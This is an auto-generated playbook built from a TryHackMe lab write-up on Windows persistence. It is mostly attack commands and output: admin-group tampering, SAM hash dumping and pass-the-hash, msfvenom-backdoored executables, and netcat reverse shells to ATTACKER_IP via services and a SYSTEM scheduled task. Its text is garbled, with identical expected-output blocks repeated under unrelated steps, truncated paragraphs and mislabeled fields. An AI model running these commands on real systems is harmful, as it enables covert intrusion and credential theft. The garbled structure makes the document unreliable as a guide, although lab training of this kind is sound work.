# Windows Local Persistence

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-278BE6E810072CA2`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Windows Local Persistence.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Windows%20Local%20Persistence.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

After gaining the first foothold on your target's internal network, you'll want to ensure you don't lose access to it before actually getting to the crown jewels. Establishing persistence is one of the first tasks we'll have as attackers when gaining access to a network. In simple terms, persistence refers to creating alternate ways to regain access to a host without going through the exploitation phase all over again. There are many reasons why you'd want to establish persistence as quick as possible, including: Re-exploitation isn't always possible: Some unstable exploits might kill the vulnerable process during exploitation, getting you a single shot at some of them. Gaining a foothold is

## Concept

After gaining the first foothold on your target's internal network, you'll want to ensure you don't lose access to it before actually getting to the crown jewels. Establishing persistence is one of the first tasks we'll have as attackers when gaining access to a network. In simple terms, persistence refers to creating alternate ways to regain access to a host without going through the exploitation phase all over again. There are many reasons why you'd want to establish persistence as quick as possible, including: Re-exploitation isn't always possible: Some unstable exploits might kill the vulnerable process during exploitation, getting you a single shot at some of them. Gaining a foothold is

## Objective

Reproduce the documented solution for Windows Local Persistence and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Tampering With Unprivileged Accounts
- Tampering With Unprivileged Accounts (command 2)
- Tampering With Unprivileged Accounts (command 3)
- Backdooring Files

## Tools

nmap, wget, netcat, python, file, impacket, evil-winrm

## Phases

### privilege_escalation: Tampering With Unprivileged Accounts

Having an administrator's credential would be the easiest way to achieve persistence in a machine. However, to make it harder for the blue team to detect us, we can manipulate unprivileged users, which usually won't be monitored as much as administrators, and grant them administrative privileges somehow. Click the Start Machine button on this task before continuing. The machine will be available on your web browser, but if you prefer connecting via RDP, you can use the following credentials: Use

Documented artifact:
ommand Prompt

C:\> net localgroup administrators thmuser0 /add

**Expected:** AttackBox

user@AttackBox$ python3.9 /opt/impacket/examples/secretsdump.py -sam sam.bak -system system.bak LOCAL

Impacket v0.9.24.dev1+20210704.162046.29ad5792 - Copyright 2021 SecureAuth Corporation

[*] Target system bootKey: 0x41325422ca00e6552bb6508215d8b426
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:1cea1d7e8899f69e89088c4cb4bbdaa3:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:9657e898170eb98b25861ef9cafe5bd6:::
thmuser1:1011:aad3b435b51404eeaad3b435b51404ee:e41fd391af74400faa4ff75868c93cce:::
[*] Cleaning up...
...
AttackBox

user@AttackBox$ evil-winrm -i {target_ip} -u Administrator -H 1cea1d7e8899f69e89088c4cb4bbdaa3
...
secedit /export /cfg config.inf
...
secedit /import /cfg config.inf /db config.sdb

secedit /configure /db config.sdb /cfg config.inf
...
Set-PSSessionConfiguration -Name Microsoft.PowerShell -showSecurityDescriptorUI
...
C:\Users\Administrator>net localgroup administrators thmuser0 /add
The command completed successful

### privilege_escalation: Tampering With Unprivileged Accounts (command 2)

Having an administrator's credential would be the easiest way to achieve persistence in a machine. However, to make it harder for the blue team to detect us, we can manipulate unprivileged users, which usually won't be monitored as much as administrators, and grant them administrative privileges somehow. Click the Start Machine button on this task before continuing. The machine will be available on your web browser, but if you prefer connecting via RDP, you can use the following credentials: Use

Documented artifact:
Command Prompt

C:\> net localgroup "Backup Operators" thmuser1 /add

**Expected:** AttackBox

user@AttackBox$ python3.9 /opt/impacket/examples/secretsdump.py -sam sam.bak -system system.bak LOCAL

Impacket v0.9.24.dev1+20210704.162046.29ad5792 - Copyright 2021 SecureAuth Corporation

[*] Target system bootKey: 0x41325422ca00e6552bb6508215d8b426
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:1cea1d7e8899f69e89088c4cb4bbdaa3:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:9657e898170eb98b25861ef9cafe5bd6:::
thmuser1:1011:aad3b435b51404eeaad3b435b51404ee:e41fd391af74400faa4ff75868c93cce:::
[*] Cleaning up...
...
AttackBox

user@AttackBox$ evil-winrm -i {target_ip} -u Administrator -H 1cea1d7e8899f69e89088c4cb4bbdaa3
...
secedit /export /cfg config.inf
...
secedit /import /cfg config.inf /db config.sdb

secedit /configure /db config.sdb /cfg config.inf
...
Set-PSSessionConfiguration -Name Microsoft.PowerShell -showSecurityDescriptorUI
...
C:\Users\Administrator>net localgroup administrators thmuser0 /add
The command completed successful

### privilege_escalation: Tampering With Unprivileged Accounts (command 3)

Having an administrator's credential would be the easiest way to achieve persistence in a machine. However, to make it harder for the blue team to detect us, we can manipulate unprivileged users, which usually won't be monitored as much as administrators, and grant them administrative privileges somehow. Click the Start Machine button on this task before continuing. The machine will be available on your web browser, but if you prefer connecting via RDP, you can use the following credentials: Use

Documented artifact:
Command Prompt

C:\> net localgroup "Remote Management Users" thmuser1 /add

**Expected:** AttackBox

user@AttackBox$ python3.9 /opt/impacket/examples/secretsdump.py -sam sam.bak -system system.bak LOCAL

Impacket v0.9.24.dev1+20210704.162046.29ad5792 - Copyright 2021 SecureAuth Corporation

[*] Target system bootKey: 0x41325422ca00e6552bb6508215d8b426
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:1cea1d7e8899f69e89088c4cb4bbdaa3:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:9657e898170eb98b25861ef9cafe5bd6:::
thmuser1:1011:aad3b435b51404eeaad3b435b51404ee:e41fd391af74400faa4ff75868c93cce:::
[*] Cleaning up...
...
AttackBox

user@AttackBox$ evil-winrm -i {target_ip} -u Administrator -H 1cea1d7e8899f69e89088c4cb4bbdaa3
...
secedit /export /cfg config.inf
...
secedit /import /cfg config.inf /db config.sdb

secedit /configure /db config.sdb /cfg config.inf
...
Set-PSSessionConfiguration -Name Microsoft.PowerShell -showSecurityDescriptorUI
...
C:\Users\Administrator>net localgroup administrators thmuser0 /add
The command completed successful

### analysis: Backdooring Files

Another method of establishing persistence consists of tampering with some files we know the user interacts with regularly. By performing some modifications to such files, we can plant backdoors that will get executed whenever the user accesses them. Since we don't want to create any alerts that could blow our cover, the files we alter must keep working for the user as expected. While there are many opportunities to plant backdoors, we will check the most commonly used ones. Executable Files If

Documented artifact:
msfvenom -a x64 --platform windows -x putty.exe -k -p windows/x64/shell_reverse_tcp lhost=ATTACKER_IP lport=4444 -b "\x00" -f exe -o puttyX.exe

**Expected:** Start-Process -NoNewWindow "c:\tools\nc64.exe" "-e cmd.exe ATTACKER_IP 4445"

C:\Windows\System32\calc.exe
...
AttackBox

user@AttackBox$ nc -lvp 4445
...
Start-Process -NoNewWindow "c:\tools\nc64.exe" "-e cmd.exe ATTACKER_IP 4448"
C:\Windows\system32\NOTEPAD.EXE $args[0]

### analysis: Backdooring Files (command 2)

Another method of establishing persistence consists of tampering with some files we know the user interacts with regularly. By performing some modifications to such files, we can plant backdoors that will get executed whenever the user accesses them. Since we don't want to create any alerts that could blow our cover, the files we alter must keep working for the user as expected. While there are many opportunities to plant backdoors, we will check the most commonly used ones. Executable Files If

Documented artifact:
──(kali㉿kali)-[~/payloads]
└─$ ls
index.raw  launcher.bat  liv0ff.ps1  live0fftheland.dll  payload.hta  thm.hta

Start-Process -NoNewWindow "c:\tools\nc64.exe" "-e cmd.exe {target_ip} 4445"

C:\Windows\System32\calc.exe

┌──(kali㉿kali)-[~/payloads]
└─$ nc -lvp 4445        
Ncat: Version 7.92 ( https://nmap.org/ncat )
Ncat: Listening on :::4445
Ncat: Listening on 0.0.0.0:4445
Ncat: Connection from {target_ip}.
Ncat: Connection from {target_ip}:49732.
Microsoft Windows [Version 10.0.17763.1821]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Users\Administrator>cd C:\flags
cd C:\flags

C:\flags>.\flag5.exe
.\flag5.exe
<REDACTED_FLAG>

**Expected:** Start-Process -NoNewWindow "c:\tools\nc64.exe" "-e cmd.exe ATTACKER_IP 4445"

C:\Windows\System32\calc.exe
...
AttackBox

user@AttackBox$ nc -lvp 4445
...
Start-Process -NoNewWindow "c:\tools\nc64.exe" "-e cmd.exe ATTACKER_IP 4448"
C:\Windows\system32\NOTEPAD.EXE $args[0]

### analysis: Backdooring Files (command 3)

Another method of establishing persistence consists of tampering with some files we know the user interacts with regularly. By performing some modifications to such files, we can plant backdoors that will get executed whenever the user accesses them. Since we don't want to create any alerts that could blow our cover, the files we alter must keep working for the user as expected. While there are many opportunities to plant backdoors, we will check the most commonly used ones. Executable Files If

Documented artifact:
PS C:\Users\Administrator> Start-Process -NoNewWindow "c:\tools\nc64.exe" "-e cmd.exe {target_ip} 4448"
PS C:\Users\Administrator> C:\Windows\system32\NOTEPAD.EXE $args[0]

┌──(kali㉿kali)-[~/payloads]
└─$ nc -lvp 4448
Ncat: Version 7.92 ( https://nmap.org/ncat )
Ncat: Listening on :::4448
Ncat: Listening on 0.0.0.0:4448
Ncat: Connection from {target_ip}.
Ncat: Connection from {target_ip}:49804.
Microsoft Windows [Version 10.0.17763.1821]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Users\Administrator>cd C:\flags
cd C:\flags

C:\flags>.\flag6.exe
.\flag6.exe
<REDACTED_FLAG>

**Expected:** Start-Process -NoNewWindow "c:\tools\nc64.exe" "-e cmd.exe ATTACKER_IP 4445"

C:\Windows\System32\calc.exe
...
AttackBox

user@AttackBox$ nc -lvp 4445
...
Start-Process -NoNewWindow "c:\tools\nc64.exe" "-e cmd.exe ATTACKER_IP 4448"
C:\Windows\system32\NOTEPAD.EXE $args[0]

### analysis: Abusing Services

Windows services offer a great way to establish persistence since they can be configured to run in the background whenever the victim machine is started. If we can leverage any service to run something for us, we can regain control of the victim machine each time it is started. A service is basically an executable that runs in the background. When configuring a service, you define which executable will be used and select if the service will automatically run when the machine starts or should be

Documented artifact:
sc.exe create THMservice binPath= "net user Administrator Passwd123" start= auto
sc.exe start THMservice

**Expected:** Command Prompt

C:\> sc.exe qc THMService3
[SC] QueryServiceConfig SUCCESS

SERVICE_NAME: THMService3
        TYPE               : 10  WIN32_OWN_PROCESS
        START_TYPE         : 2 AUTO_START
        ERROR_CONTROL      : 1   NORMAL
        BINARY_PATH_NAME   : C:\MyService\THMService.exe
        LOAD_ORDER_GROUP   :
        TAG                : 0
        DISPLAY_NAME       : THMService3
        DEPENDENCIES       : 
        SERVICE_START_NAME : NT AUTHORITY\Local Service
...
Command Prompt

C:\> sc.exe qc THMservice3
[SC] QueryServiceConfig SUCCESS

SERVICE_NAME: THMservice3
        TYPE               : 10  WIN32_OWN_PROCESS
        START_TYPE         : 2   AUTO_START
        ERROR_CONTROL      : 1   NORMAL
        BINARY_PATH_NAME   : C:\Windows\rev-svc2.exe
        LOAD_ORDER_GROUP   :
        TAG                : 0
        DISPLAY_NAME       : THMservice3
        DEPENDENCIES       :
        SERVICE_START_NAME : LocalSystem
...
┌──(kali㉿kali)-[~/payloads]
└─$ msfvenom -p windows/x64/shell_reverse_tcp LHOST={target_ip} LPORT=4448 -f exe-service -o rev-svc.exe
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting

### analysis: Abusing Services (command 2)

Windows services offer a great way to establish persistence since they can be configured to run in the background whenever the victim machine is started. If we can leverage any service to run something for us, we can regain control of the victim machine each time it is started. A service is basically an executable that runs in the background. When configuring a service, you define which executable will be used and select if the service will automatically run when the machine starts or should be

Documented artifact:
AttackBox

user@AttackBox$ msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4448 -f exe-service -o rev-svc.exe

**Expected:** Command Prompt

C:\> sc.exe qc THMService3
[SC] QueryServiceConfig SUCCESS

SERVICE_NAME: THMService3
        TYPE               : 10  WIN32_OWN_PROCESS
        START_TYPE         : 2 AUTO_START
        ERROR_CONTROL      : 1   NORMAL
        BINARY_PATH_NAME   : C:\MyService\THMService.exe
        LOAD_ORDER_GROUP   :
        TAG                : 0
        DISPLAY_NAME       : THMService3
        DEPENDENCIES       : 
        SERVICE_START_NAME : NT AUTHORITY\Local Service
...
Command Prompt

C:\> sc.exe qc THMservice3
[SC] QueryServiceConfig SUCCESS

SERVICE_NAME: THMservice3
        TYPE               : 10  WIN32_OWN_PROCESS
        START_TYPE         : 2   AUTO_START
        ERROR_CONTROL      : 1   NORMAL
        BINARY_PATH_NAME   : C:\Windows\rev-svc2.exe
        LOAD_ORDER_GROUP   :
        TAG                : 0
        DISPLAY_NAME       : THMservice3
        DEPENDENCIES       :
        SERVICE_START_NAME : LocalSystem
...
┌──(kali㉿kali)-[~/payloads]
└─$ msfvenom -p windows/x64/shell_reverse_tcp LHOST={target_ip} LPORT=4448 -f exe-service -o rev-svc.exe
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting

### analysis: Abusing Services (command 3)

Windows services offer a great way to establish persistence since they can be configured to run in the background whenever the victim machine is started. If we can leverage any service to run something for us, we can regain control of the victim machine each time it is started. A service is basically an executable that runs in the background. When configuring a service, you define which executable will be used and select if the service will automatically run when the machine starts or should be

Documented artifact:
sc.exe create THMservice2 binPath= "C:\windows\rev-svc.exe" start= auto
sc.exe start THMservice2

**Expected:** Command Prompt

C:\> sc.exe qc THMService3
[SC] QueryServiceConfig SUCCESS

SERVICE_NAME: THMService3
        TYPE               : 10  WIN32_OWN_PROCESS
        START_TYPE         : 2 AUTO_START
        ERROR_CONTROL      : 1   NORMAL
        BINARY_PATH_NAME   : C:\MyService\THMService.exe
        LOAD_ORDER_GROUP   :
        TAG                : 0
        DISPLAY_NAME       : THMService3
        DEPENDENCIES       : 
        SERVICE_START_NAME : NT AUTHORITY\Local Service
...
Command Prompt

C:\> sc.exe qc THMservice3
[SC] QueryServiceConfig SUCCESS

SERVICE_NAME: THMservice3
        TYPE               : 10  WIN32_OWN_PROCESS
        START_TYPE         : 2   AUTO_START
        ERROR_CONTROL      : 1   NORMAL
        BINARY_PATH_NAME   : C:\Windows\rev-svc2.exe
        LOAD_ORDER_GROUP   :
        TAG                : 0
        DISPLAY_NAME       : THMservice3
        DEPENDENCIES       :
        SERVICE_START_NAME : LocalSystem
...
┌──(kali㉿kali)-[~/payloads]
└─$ msfvenom -p windows/x64/shell_reverse_tcp LHOST={target_ip} LPORT=4448 -f exe-service -o rev-svc.exe
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting

### analysis: Abusing Scheduled Tasks

We can also use scheduled tasks to establish persistence if needed. There are several ways to schedule the execution of a payload in Windows systems. Let's look at some of them: Task Scheduler The most common way to schedule tasks is using the built-in Windows task scheduler. The task scheduler allows for granular control of when your task will start, allowing you to configure tasks that will activate at specific hours, repeat periodically or even trigger when specific system events occur. From

Documented artifact:
Command Prompt

C:\> schtasks /create /sc minute /mo 1 /tn THM-TaskBackdoor /tr "c:\tools\nc64 -e cmd.exe ATTACKER_IP 4449" /ru SYSTEM
SUCCESS: The scheduled task "THM-TaskBackdoor" has successfully been created.

**Expected:** AttackBox

user@AttackBox$ nc -lvp 4449

### analysis: Abusing Scheduled Tasks (command 2)

We can also use scheduled tasks to establish persistence if needed. There are several ways to schedule the execution of a payload in Windows systems. Let's look at some of them: Task Scheduler The most common way to schedule tasks is using the built-in Windows task scheduler. The task scheduler allows for granular control of when your task will start, allowing you to configure tasks that will activate at specific hours, repeat periodically or even trigger when specific system events occur. From

Documented artifact:
Command Prompt

C:\> schtasks /query /tn thm-taskbackdoor

Folder: \
TaskName                                 Next Run Time          Status
======================================== ====================== ===============
thm-taskbackdoor                         5/25/2022 8:08:00 AM   Ready

**Expected:** AttackBox

user@AttackBox$ nc -lvp 4449

### analysis: Abusing Scheduled Tasks (command 3)

We can also use scheduled tasks to establish persistence if needed. There are several ways to schedule the execution of a payload in Windows systems. Let's look at some of them: Task Scheduler The most common way to schedule tasks is using the built-in Windows task scheduler. The task scheduler allows for granular control of when your task will start, allowing you to configure tasks that will activate at specific hours, repeat periodically or even trigger when specific system events occur. From

Documented artifact:
Command Prompt

C:\> c:\tools\pstools\PsExec64.exe -s -i regedit

**Expected:** AttackBox

user@AttackBox$ nc -lvp 4449

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Windows Local Persistence.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Windows%20Local%20Persistence.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
